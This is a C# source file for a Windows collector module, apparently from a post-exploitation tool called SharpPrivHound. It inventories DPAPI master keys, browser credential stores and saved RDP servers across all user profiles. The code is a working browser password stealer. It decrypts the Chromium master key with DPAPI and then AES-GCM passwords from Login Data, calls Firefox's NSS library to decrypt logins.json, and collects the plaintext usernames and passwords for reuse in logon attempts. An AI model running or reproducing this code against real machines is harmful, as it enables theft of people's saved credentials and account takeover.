using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Runtime.InteropServices;
using Microsoft.Win32;
using Newtonsoft.Json.Linq;
using Org.BouncyCastle.Crypto.Parameters;
using Org.BouncyCastle.Crypto.Modes;
using Org.BouncyCastle.Crypto.Engines;
using SharpPrivHound.Interfaces;
using SharpPrivHound.Utils;

namespace SharpPrivHound.Collectors
{
    public class DpapiBrowserCollector : ICollector
    {
        public string Name => "DpapiBrowser";
        public void PrintConsole(GraphBuilder graph) => CollectorConsole.PrintSection(graph, Name);

        [StructLayout(LayoutKind.Sequential)]
        private struct TsecItem
        {
            public int Type;
            public IntPtr Data;
            public int Length;
        }

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate long NssInitDelegate(string configDirectory);

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate int Pk11DecryptDelegate(ref TsecItem input,
            ref TsecItem output, int context);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        private static extern IntPtr LoadLibrary(string fileName);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GetProcAddress(IntPtr module, string procedureName);

        private static IntPtr _nssModule = IntPtr.Zero;

        public void Execute(GraphBuilder graph)
        {
            Logger.Status("Checking DPAPI artifacts and browser credential stores...", "info");
            int count = 0;
            count += CheckDpapiMasterKeys(graph);
            count += CheckBrowserStores(graph);
            count += ExtractChromiumCredentials(graph);
            count += ExtractFirefoxCredentials(graph);
            count += CheckSavedRdp(graph);

            Logger.Status($"Found {count} DPAPI/browser inventory item(s)",
                count > 0 ? "finding" : "info");
        }

        private int CheckDpapiMasterKeys(GraphBuilder graph)
        {
            int count = 0;
            string currentUserId = graph.NewId("user", Environment.UserName);
            string systemDrive = Environment.GetEnvironmentVariable("SystemDrive") ?? "C:";
            string usersRoot = Path.Combine(systemDrive, "Users");
            if (!Directory.Exists(usersRoot)) return 0;

            try
            {
                foreach (string profile in Directory.GetDirectories(usersRoot))
                {
                    string protectRoot = Path.Combine(profile,
                        @"AppData\Roaming\Microsoft\Protect");
                    if (!Directory.Exists(protectRoot)) continue;

                    foreach (string file in EnumerateFiles(protectRoot, 4))
                    {
                        if (file.EndsWith("Preferred", StringComparison.OrdinalIgnoreCase))
                            continue;

                        string nodeId = graph.NewId("dpapi", file);
                        graph.AddNode(nodeId, new[] { "PHDPAPIKey" },
                            new Dictionary<string, object>
                            {
                                { "name", $"DPAPI:{Path.GetFileName(file)}@{graph.Hostname}" },
                                { "file_path", file },
                                { "profile_path", profile },
                                { "hostname", graph.Hostname }
                            });
                        graph.AddEdge(currentUserId, nodeId, "PHCanAccessDPAPIKey",
                            new Dictionary<string, object>
                            {
                                { "mitre", "T1555.003" },
                                { "source", "DPAPI master-key artifact" }
                            });
                        graph.AddFinding("DpapiMasterKey", "MEDIUM",
                            $"DPAPI master-key artifact found: {file}",
                            "Review current user context and domain backup availability before attempting credential decryption.");
                        count++;
                        if (count >= 500) return count;
                    }
                }
            }
            catch (Exception ex)
            {
                Logger.Status($"DPAPI master-key inventory error: {ex.Message}", "warn");
            }
            return count;
        }

        private int CheckBrowserStores(GraphBuilder graph)
        {
            int count = 0;
            string currentUserId = graph.NewId("user", Environment.UserName);
            string systemDrive = Environment.GetEnvironmentVariable("SystemDrive") ?? "C:";
            string usersRoot = Path.Combine(systemDrive, "Users");
            if (!Directory.Exists(usersRoot)) return 0;

            var browserFiles = new List<KeyValuePair<string, string>>
            {
                new KeyValuePair<string, string>("Chrome", @"AppData\Local\Google\Chrome\User Data"),
                new KeyValuePair<string, string>("Edge", @"AppData\Local\Microsoft\Edge\User Data"),
                new KeyValuePair<string, string>("Brave", @"AppData\Local\BraveSoftware\Brave-Browser\User Data"),
                new KeyValuePair<string, string>("Opera", @"AppData\Roaming\Opera Software\Opera Stable"),
                new KeyValuePair<string, string>("Opera GX", @"AppData\Roaming\Opera Software\Opera GX Stable")
            };

            foreach (string profile in Directory.GetDirectories(usersRoot))
            {
                foreach (KeyValuePair<string, string> browser in browserFiles)
                {
                    string browserRoot = Path.Combine(profile, browser.Value);
                    if (!Directory.Exists(browserRoot)) continue;

                    foreach (string profileDir in EnumerateDirectories(browserRoot, 2))
                    {
                        if (!Directory.Exists(profileDir)) continue;
                        string loginData = Path.Combine(profileDir, "Login Data");
                        string cookies = Path.Combine(profileDir, "Cookies");
                        string history = Path.Combine(profileDir, "History");
                        string localState = Path.Combine(browserRoot, "Local State");

                        count += AddBrowserArtifact(graph, currentUserId, browser.Key,
                            "Login database", loginData);
                        count += AddBrowserArtifact(graph, currentUserId, browser.Key,
                            "Cookie database", cookies);
                        count += AddBrowserArtifact(graph, currentUserId, browser.Key,
                            "History database", history);
                        count += AddBrowserArtifact(graph, currentUserId, browser.Key,
                            "Local State", localState);
                    }

                    if (count >= 500) return count;
                }

                string firefoxRoot = Path.Combine(profile,
                    @"AppData\Roaming\Mozilla\Firefox\Profiles");
                if (Directory.Exists(firefoxRoot))
                {
                    foreach (string firefoxProfile in EnumerateDirectories(firefoxRoot, 1))
                    {
                        count += AddBrowserArtifact(graph, currentUserId, "Firefox",
                            "Saved logins", Path.Combine(firefoxProfile, "logins.json"));
                        count += AddBrowserArtifact(graph, currentUserId, "Firefox",
                            "Primary key database", Path.Combine(firefoxProfile, "key4.db"));
                        count += AddBrowserArtifact(graph, currentUserId, "Firefox",
                            "Cookie database", Path.Combine(firefoxProfile, "cookies.sqlite"));
                        count += AddBrowserArtifact(graph, currentUserId, "Firefox",
                            "History database", Path.Combine(firefoxProfile, "places.sqlite"));
                    }
                }
            }
            return count;
        }

        private int AddBrowserArtifact(GraphBuilder graph, string currentUserId,
            string browser, string artifactType, string path)
        {
            if (string.IsNullOrEmpty(path) || !File.Exists(path)) return 0;

            string nodeId = graph.NewId("browserstore", path);
            graph.AddNode(nodeId, new[] { "PHBrowserCredentialStore" },
                new Dictionary<string, object>
                {
                    { "name", $"BROWSER:{browser}:{artifactType}@{graph.Hostname}" },
                    { "browser", browser },
                    { "artifact_type", artifactType },
                    { "file_path", path },
                    { "hostname", graph.Hostname }
                });
            graph.AddEdge(currentUserId, nodeId, "PHCanAccessBrowserStore",
                new Dictionary<string, object>
                {
                    { "mitre", "T1555.003" },
                    { "browser", browser }
                });
            graph.AddFinding("BrowserCredentialStore", "MEDIUM",
                $"{browser} {artifactType} found at {path}",
                "Review DPAPI context and authorized browser-secret recovery tools before attempting decryption.");
            Logger.Status($"{browser} {artifactType}: {path}", "finding");
            return 1;
        }

        private int ExtractChromiumCredentials(GraphBuilder graph)
        {
            int count = 0;
            string currentUserId = graph.NewId("user", Environment.UserName);
            string systemDrive = Environment.GetEnvironmentVariable("SystemDrive") ?? "C:";
            string usersRoot = Path.Combine(systemDrive, "Users");
            if (!Directory.Exists(usersRoot)) return 0;

            var browserRoots = new[]
            {
                new KeyValuePair<string, string>("Chrome", @"AppData\Local\Google\Chrome\User Data"),
                new KeyValuePair<string, string>("Edge", @"AppData\Local\Microsoft\Edge\User Data"),
                new KeyValuePair<string, string>("Brave", @"AppData\Local\BraveSoftware\Brave-Browser\User Data"),
                new KeyValuePair<string, string>("Opera", @"AppData\Roaming\Opera Software\Opera Stable"),
                new KeyValuePair<string, string>("Opera GX", @"AppData\Roaming\Opera Software\Opera GX Stable")
            };

            foreach (string profile in Directory.GetDirectories(usersRoot))
            {
                foreach (KeyValuePair<string, string> browser in browserRoots)
                {
                    string browserRoot = Path.Combine(profile, browser.Value);
                    if (!Directory.Exists(browserRoot)) continue;

                    byte[] masterKey = LoadChromiumMasterKey(
                        Path.Combine(browserRoot, "Local State"));
                    foreach (string profileDir in EnumerateDirectories(browserRoot, 2))
                    {
                        string loginData = Path.Combine(profileDir, "Login Data");
                        if (!File.Exists(loginData)) continue;

                        count += ExtractChromiumLoginDatabase(
                            graph, currentUserId, browser.Key, loginData, masterKey);
                        if (count >= 250) return count;
                    }
                }
            }
            return count;
        }

        private int ExtractChromiumLoginDatabase(GraphBuilder graph, string currentUserId,
            string browser, string loginData, byte[] masterKey)
        {
            int count = 0;
            string tempPath = null;
            try
            {
                tempPath = Path.GetTempFileName();
                File.Copy(loginData, tempPath, true);

                using (var connection = new SQLiteConnection(
                    "Data Source=" + tempPath + ";Version=3;Read Only=True"))
                {
                    connection.Open();
                    using (var command = new SQLiteCommand(
                        "SELECT origin_url, username_value, password_value FROM logins", connection))
                    using (SQLiteDataReader reader = command.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            string origin = reader.IsDBNull(0) ? null : reader.GetString(0);
                            string username = reader.IsDBNull(1) ? null : reader.GetString(1);
                            byte[] encryptedPassword = reader.IsDBNull(2)
                                ? null
                                : (byte[])reader.GetValue(2);
                            if (string.IsNullOrEmpty(username) || encryptedPassword == null ||
                                encryptedPassword.Length == 0)
                                continue;

                            string password = DecryptChromiumPassword(encryptedPassword, masterKey);
                            if (string.IsNullOrEmpty(password)) continue;

                            string credentialId = graph.NewId("browsercred",
                                $"{browser}|{origin}|{username}");
                            graph.AddNode(credentialId, new[] { "PHBrowserCredential" },
                                new Dictionary<string, object>
                                {
                                    { "name", $"BROWSER:{browser}:{username}@{graph.Hostname}" },
                                    { "source", browser + " Login Data" },
                                    { "browser", browser },
                                    { "origin", origin },
                                    { "username", username },
                                    { "hostname", graph.Hostname }
                                });
                            graph.AddEdge(currentUserId, credentialId, "PHCanReadBrowserCredential",
                                new Dictionary<string, object>
                                {
                                    { "mitre", "T1555.003" },
                                    { "browser", browser }
                                });
                            graph.ExtractedCreds.Add(new Dictionary<string, string>
                            {
                                { "source", browser + "LoginData" },
                                { "username", username },
                                { "password", password },
                                { "nodeId", credentialId }
                            });
                            graph.AddFinding("BrowserCredential", "HIGH",
                                $"{browser} saved credential for {origin ?? "unknown origin"} ({username})",
                                "Credential was recovered and is available for authorized LogonUser validation.");
                            count++;
                            if (count >= 250) break;
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                Logger.Status($"Browser login extraction failed for {browser}: {ex.Message}", "warn");
            }
            finally
            {
                if (!string.IsNullOrEmpty(tempPath))
                {
                    try { File.Delete(tempPath); } catch { }
                }
            }
            return count;
        }

        private static byte[] LoadChromiumMasterKey(string localStatePath)
        {
            if (!File.Exists(localStatePath)) return null;
            try
            {
                JObject state = JObject.Parse(File.ReadAllText(localStatePath));
                string encodedKey = state["os_crypt"]?["encrypted_key"]?.Value<string>();
                if (string.IsNullOrEmpty(encodedKey)) return null;

                byte[] encryptedKey = Convert.FromBase64String(encodedKey);
                if (encryptedKey.Length >= 5 &&
                    Encoding.ASCII.GetString(encryptedKey, 0, 5) == "DPAPI")
                {
                    byte[] dpapiBlob = new byte[encryptedKey.Length - 5];
                    Array.Copy(encryptedKey, 5, dpapiBlob, 0, dpapiBlob.Length);
                    return ProtectedData.Unprotect(
                        dpapiBlob, null, DataProtectionScope.CurrentUser);
                }
            }
            catch { }
            return null;
        }

        private static string DecryptChromiumPassword(byte[] encryptedPassword,
            byte[] masterKey)
        {
            try
            {
                if (encryptedPassword.Length >= 3 &&
                    Encoding.ASCII.GetString(encryptedPassword, 0, 3) == "v10")
                {
                    if (masterKey == null || encryptedPassword.Length < 15) return null;
                    byte[] nonce = new byte[12];
                    Array.Copy(encryptedPassword, 3, nonce, 0, nonce.Length);
                    byte[] ciphertextAndTag = new byte[encryptedPassword.Length - 15];
                    Array.Copy(encryptedPassword, 15, ciphertextAndTag, 0,
                        ciphertextAndTag.Length);

                    var cipher = new GcmBlockCipher(new AesEngine());
                    cipher.Init(false,
                        new AeadParameters(new KeyParameter(masterKey), 128, nonce, null));
                    byte[] plaintext = new byte[cipher.GetOutputSize(ciphertextAndTag.Length)];
                    int length = cipher.ProcessBytes(ciphertextAndTag, 0,
                        ciphertextAndTag.Length, plaintext, 0);
                    length += cipher.DoFinal(plaintext, length);
                    return Encoding.UTF8.GetString(plaintext, 0, length).TrimEnd('\0');
                }

                if (encryptedPassword.Length >= 3 &&
                    Encoding.ASCII.GetString(encryptedPassword, 0, 3) == "v11")
                {
                    if (masterKey == null || encryptedPassword.Length < 15) return null;
                    byte[] nonce = new byte[12];
                    Array.Copy(encryptedPassword, 3, nonce, 0, nonce.Length);
                    byte[] ciphertextAndTag = new byte[encryptedPassword.Length - 15];
                    Array.Copy(encryptedPassword, 15, ciphertextAndTag, 0,
                        ciphertextAndTag.Length);

                    var cipher = new GcmBlockCipher(new AesEngine());
                    cipher.Init(false,
                        new AeadParameters(new KeyParameter(masterKey), 128, nonce, null));
                    byte[] plaintext = new byte[cipher.GetOutputSize(ciphertextAndTag.Length)];
                    int length = cipher.ProcessBytes(ciphertextAndTag, 0,
                        ciphertextAndTag.Length, plaintext, 0);
                    length += cipher.DoFinal(plaintext, length);
                    return Encoding.UTF8.GetString(plaintext, 0, length).TrimEnd('\0');
                }

                return Encoding.UTF8.GetString(
                    ProtectedData.Unprotect(encryptedPassword, null,
                        DataProtectionScope.CurrentUser));
            }
            catch
            {
                return null;
            }
        }

        private int ExtractFirefoxCredentials(GraphBuilder graph)
        {
            int count = 0;
            string currentUserId = graph.NewId("user", Environment.UserName);
            string systemDrive = Environment.GetEnvironmentVariable("SystemDrive") ?? "C:";
            string usersRoot = Path.Combine(systemDrive, "Users");
            if (!Directory.Exists(usersRoot)) return 0;

            try
            {
                foreach (string profile in Directory.GetDirectories(usersRoot))
                {
                    string firefoxRoot = Path.Combine(profile,
                        @"AppData\Roaming\Mozilla\Firefox\Profiles");
                    if (!Directory.Exists(firefoxRoot)) continue;

                    foreach (string firefoxProfile in EnumerateDirectories(firefoxRoot, 1))
                    {
                        string loginsPath = Path.Combine(firefoxProfile, "logins.json");
                        if (!File.Exists(loginsPath) || !File.Exists(
                            Path.Combine(firefoxProfile, "key4.db"))) continue;

                        if (!InitializeFirefoxNss(firefoxProfile)) continue;

                        JObject logins = JObject.Parse(File.ReadAllText(loginsPath));
                        JArray entries = logins["logins"] as JArray;
                        if (entries == null) continue;

                        foreach (JObject entry in entries)
                        {
                            string origin = entry.Value<string>("hostname");
                            string usernameCipher = entry.Value<string>("encryptedUsername");
                            string passwordCipher = entry.Value<string>("encryptedPassword");
                            if (string.IsNullOrEmpty(usernameCipher) ||
                                string.IsNullOrEmpty(passwordCipher)) continue;

                            string username = DecryptFirefoxValue(usernameCipher);
                            string password = DecryptFirefoxValue(passwordCipher);
                            if (string.IsNullOrEmpty(username) ||
                                string.IsNullOrEmpty(password)) continue;

                            string credentialId = graph.NewId("browsercred",
                                $"Firefox|{origin}|{username}");
                            graph.AddNode(credentialId, new[] { "PHBrowserCredential" },
                                new Dictionary<string, object>
                                {
                                    { "name", $"BROWSER:Firefox:{username}@{graph.Hostname}" },
                                    { "source", "Firefox logins.json" },
                                    { "browser", "Firefox" },
                                    { "origin", origin },
                                    { "username", username },
                                    { "hostname", graph.Hostname }
                                });
                            graph.AddEdge(currentUserId, credentialId,
                                "PHCanReadBrowserCredential",
                                new Dictionary<string, object>
                                {
                                    { "mitre", "T1555.003" },
                                    { "browser", "Firefox" }
                                });
                            graph.ExtractedCreds.Add(new Dictionary<string, string>
                            {
                                { "source", "FirefoxLogins" },
                                { "username", username },
                                { "password", password },
                                { "nodeId", credentialId }
                            });
                            graph.AddFinding("BrowserCredential", "HIGH",
                                $"Firefox saved credential for {origin ?? "unknown origin"} ({username})",
                                "Credential was recovered and is available for authorized LogonUser validation.");
                            count++;
                            if (count >= 250) return count;
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                Logger.Status($"Firefox login extraction failed: {ex.Message}", "warn");
            }
            return count;
        }

        private static bool InitializeFirefoxNss(string profileDirectory)
        {
            try
            {
                string[] candidateRoots =
                {
                    Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles),
                    Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86),
                    Environment.GetEnvironmentVariable("SystemDrive") + @"\Program Files",
                    Environment.GetEnvironmentVariable("SystemDrive") + @"\Program Files (x86)"
                };

                foreach (string root in candidateRoots)
                {
                    if (string.IsNullOrEmpty(root)) continue;
                    string firefoxRoot = Path.Combine(root, @"Mozilla Firefox");
                    if (!Directory.Exists(firefoxRoot)) continue;

                    LoadLibrary(Path.Combine(firefoxRoot, "mozglue.dll"));
                    _nssModule = LoadLibrary(Path.Combine(firefoxRoot, "nss3.dll"));
                    if (_nssModule == IntPtr.Zero) continue;

                    IntPtr initAddress = GetProcAddress(_nssModule, "NSS_Init");
                    if (initAddress == IntPtr.Zero) continue;
                    var init = (NssInitDelegate)Marshal.GetDelegateForFunctionPointer(
                        initAddress, typeof(NssInitDelegate));
                    return init(profileDirectory) == 0;
                }
            }
            catch { }
            return false;
        }

        private static string DecryptFirefoxValue(string cipherText)
        {
            if (_nssModule == IntPtr.Zero ||
                string.IsNullOrEmpty(cipherText)) return null;

            IntPtr encryptedPointer = IntPtr.Zero;
            try
            {
                byte[] encrypted = Convert.FromBase64String(cipherText);
                encryptedPointer = Marshal.AllocHGlobal(encrypted.Length);
                Marshal.Copy(encrypted, 0, encryptedPointer, encrypted.Length);

                TsecItem input = new TsecItem
                {
                    Type = 0,
                    Data = encryptedPointer,
                    Length = encrypted.Length
                };
                TsecItem output = new TsecItem();

                IntPtr decryptAddress = GetProcAddress(_nssModule, "PK11SDR_Decrypt");
                if (decryptAddress == IntPtr.Zero) return null;
                var decrypt = (Pk11DecryptDelegate)Marshal.GetDelegateForFunctionPointer(
                    decryptAddress, typeof(Pk11DecryptDelegate));

                if (decrypt(ref input, ref output, 0) != 0 || output.Length <= 0)
                    return null;

                byte[] plaintext = new byte[output.Length];
                Marshal.Copy(output.Data, plaintext, 0, output.Length);
                return Encoding.UTF8.GetString(plaintext).TrimEnd('\0');
            }
            catch
            {
                return null;
            }
            finally
            {
                if (encryptedPointer != IntPtr.Zero)
                    Marshal.FreeHGlobal(encryptedPointer);
            }
        }

        private int CheckSavedRdp(GraphBuilder graph)
        {
            int count = 0;
            string currentUserId = graph.NewId("user", Environment.UserName);

            try
            {
                using (RegistryKey servers = Registry.CurrentUser.OpenSubKey(
                    @"Software\Microsoft\Terminal Server Client\Servers"))
                {
                    if (servers != null)
                    {
                        foreach (string server in servers.GetSubKeyNames())
                        {
                            using (RegistryKey entry = servers.OpenSubKey(server))
                            {
                                if (entry == null) continue;
                                string usernameHint = entry.GetValue("UsernameHint")?.ToString();
                                string nodeId = graph.NewId("rdp", server);
                                graph.AddNode(nodeId, new[] { "PHRDPConnection" },
                                    new Dictionary<string, object>
                                    {
                                        { "name", $"RDP:{server}@{graph.Hostname}" },
                                        { "server", server },
                                        { "username_hint", usernameHint },
                                        { "hostname", graph.Hostname }
                                    });
                                graph.AddEdge(currentUserId, nodeId, "PHHasSavedRDP",
                                    new Dictionary<string, object>
                                    {
                                        { "mitre", "T1552.002" }
                                    });
                                graph.AddFinding("SavedRDPConnection", "LOW",
                                    $"Saved RDP connection: {server}",
                                    "Review the registry entry and associated user profile for reusable credentials.");
                                count++;
                            }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                Logger.Status($"Saved RDP inventory error: {ex.Message}", "warn");
            }
            return count;
        }

        private static IEnumerable<string> EnumerateDirectories(string root, int maxDepth)
        {
            var result = new List<string>();
            var pending = new Stack<KeyValuePair<string, int>>();
            pending.Push(new KeyValuePair<string, int>(root, 0));
            int visited = 0;

            while (pending.Count > 0 && visited < 300)
            {
                KeyValuePair<string, int> item = pending.Pop();
                if (item.Value > maxDepth) continue;
                visited++;
                result.Add(item.Key);

                if (item.Value < maxDepth)
                {
                    try
                    {
                        foreach (string directory in Directory.GetDirectories(item.Key))
                            pending.Push(new KeyValuePair<string, int>(directory, item.Value + 1));
                    }
                    catch { }
                }
            }
            return result;
        }

        private static IEnumerable<string> EnumerateFiles(string root, int maxDepth)
        {
            var result = new List<string>();
            var pending = new Stack<KeyValuePair<string, int>>();
            pending.Push(new KeyValuePair<string, int>(root, 0));
            int visitedDirectories = 0;

            while (pending.Count > 0 && result.Count < 500)
            {
                KeyValuePair<string, int> item = pending.Pop();
                if (item.Value > maxDepth) continue;
                visitedDirectories++;
                if (visitedDirectories > 300) break;

                try
                {
                    foreach (string file in Directory.GetFiles(item.Key))
                    {
                        result.Add(file);
                        if (result.Count >= 500) break;
                    }
                    if (item.Value < maxDepth)
                    {
                        foreach (string directory in Directory.GetDirectories(item.Key))
                            pending.Push(new KeyValuePair<string, int>(directory, item.Value + 1));
                    }
                }
                catch { }
            }
            return result;
        }
    }
}
